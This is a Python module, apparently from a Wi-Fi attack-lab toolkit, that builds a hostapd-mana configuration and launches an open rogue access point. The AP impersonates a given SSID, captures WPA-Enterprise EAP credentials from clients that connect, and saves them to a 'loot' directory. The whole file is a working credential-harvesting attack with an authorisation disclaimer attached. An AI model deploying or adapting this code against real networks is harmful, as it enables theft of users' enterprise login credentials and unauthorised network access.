"""WPA-Enterprise / EAP credential capture via hostapd-mana.

This is intentionally capability-gated: it only appears if ``hostapd-mana`` is
installed.  The AP is open and uses hostapd-mana's EAP logging.  Use only on
networks and clients you are authorized to test.
"""

from __future__ import annotations

import datetime as dt
import os
import subprocess
import threading
import time
from pathlib import Path

from . import radio
from .capability import run as run_cmd, tool


def available() -> bool:
    return tool("hostapd-mana") is not None


def loot_root(paths) -> Path:
    return Path(paths.data) / "loot" / "attacklab" / "eap"


def build_config(iface: str, ssid: str, channel: int, output: Path) -> str:
    name = " ".join(str(ssid or "").replace("#", "").split())[:32] or "Free Wifi"
    return (
        "interface=%s\n"
        "driver=nl80211\n"
        "ssid=%s\n"
        "hw_mode=g\n"
        "channel=%d\n"
        "auth_algs=1\n"
        "wpa=0\n"
        "mana_wpaout=%s\n"
        "mana_eapsuccess=1\n"
        "mana_eap_failure=0\n"
        "ignore_broadcast_ssid=0\n"
        % (iface, name, max(1, min(14, int(channel))), output)
    )


def _pump(pipe, job) -> None:
    try:
        for line in pipe:
            text = line.rstrip()
            if text:
                job.log(text)
    except (OSError, ValueError):
        pass


def _restore_iface(iface: str, job) -> None:
    run_cmd(["ip", "link", "set", iface, "down"], timeout=6)
    run_cmd(["iw", "dev", iface, "set", "type", "managed"], timeout=8)
    run_cmd(["ip", "link", "set", iface, "up"], timeout=6)
    if tool("nmcli") is not None:
        run_cmd(["nmcli", "device", "set", iface, "managed", "yes"], timeout=8)
    job.log(f"+ restored {iface} to managed mode")


def run(paths, iface: str, ssid: str, channel: int, duration: int, job) -> bool:
    binary = tool("hostapd-mana")
    if not binary:
        job.log("!hostapd-mana is not installed")
        return False
    held = radio.acquire("eap")
    if not held.ok:
        job.log(f"!radio busy with {held.holder}")
        return False
    root = loot_root(paths) / dt.datetime.now().strftime("eap-%Y%m%d-%H%M%S")
    output = root / "eap-credentials.txt"
    config = root / "hostapd-mana.conf"
    proc = None
    try:
        root.mkdir(parents=True, exist_ok=True, mode=0o700)
        try:
            os.chmod(root, 0o700)
        except OSError:
            pass
        config.write_text(build_config(iface, ssid, channel, output),
                          encoding="utf-8")
        try:
            os.chmod(config, 0o600)
        except OSError:
            pass
        if tool("nmcli") is not None:
            run_cmd(["nmcli", "device", "set", iface, "managed", "no"], timeout=8)
        run_cmd(["ip", "link", "set", iface, "down"], timeout=6)
        run_cmd(["iw", "dev", iface, "set", "type", "managed"], timeout=8)
        run_cmd(["ip", "link", "set", iface, "up"], timeout=6)
        run_cmd(["ip", "addr", "replace", "10.10.10.1/24", "dev", iface], timeout=8)
        job.log("$ " + binary + " " + str(config))
        try:
            proc = subprocess.Popen(
                [binary, str(config)], stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL,
                text=True, bufsize=1, errors="replace", start_new_session=True,
            )
        except OSError as exc:
            job.log(f"!hostapd-mana: {exc}")
            return False
        if proc.stdout is not None:
            threading.Thread(target=_pump, args=(proc.stdout, job), daemon=True).start()
        started = time.monotonic()
        limit = max(15, min(1800, int(duration)))
        while time.monotonic() - started < limit:
            if job.cancel_event.is_set():
                break
            if proc.poll() is not None:
                job.log(f"!hostapd-mana exited {proc.returncode}")
                break
            remaining = max(0.0, limit - (time.monotonic() - started))
            job.progress(min(1.0, 1 - remaining / limit), f"{int(remaining)}s left")
            time.sleep(0.3)
        if output.exists() and output.stat().st_size:
            try:
                os.chmod(output, 0o600)
            except OSError:
                pass
            try:
                text = output.read_text(encoding="utf-8", errors="replace")
                for line in text.splitlines()[-20:]:
                    job.log("+ eap: " + line[:200])
            except OSError:
                pass
            job.log(f"+ EAP capture {output}")
        else:
            job.log("!no EAP credentials captured")
        return True
    finally:
        if proc is not None:
            try:
                proc.terminate()
                proc.wait(timeout=4)
            except (OSError, subprocess.TimeoutExpired):
                try:
                    proc.kill()
                except OSError:
                    pass
        run_cmd(["ip", "addr", "del", "10.10.10.1/24", "dev", iface], timeout=6)
        _restore_iface(iface, job)
        radio.release("eap")
        job.log(f"+ loot {root}")
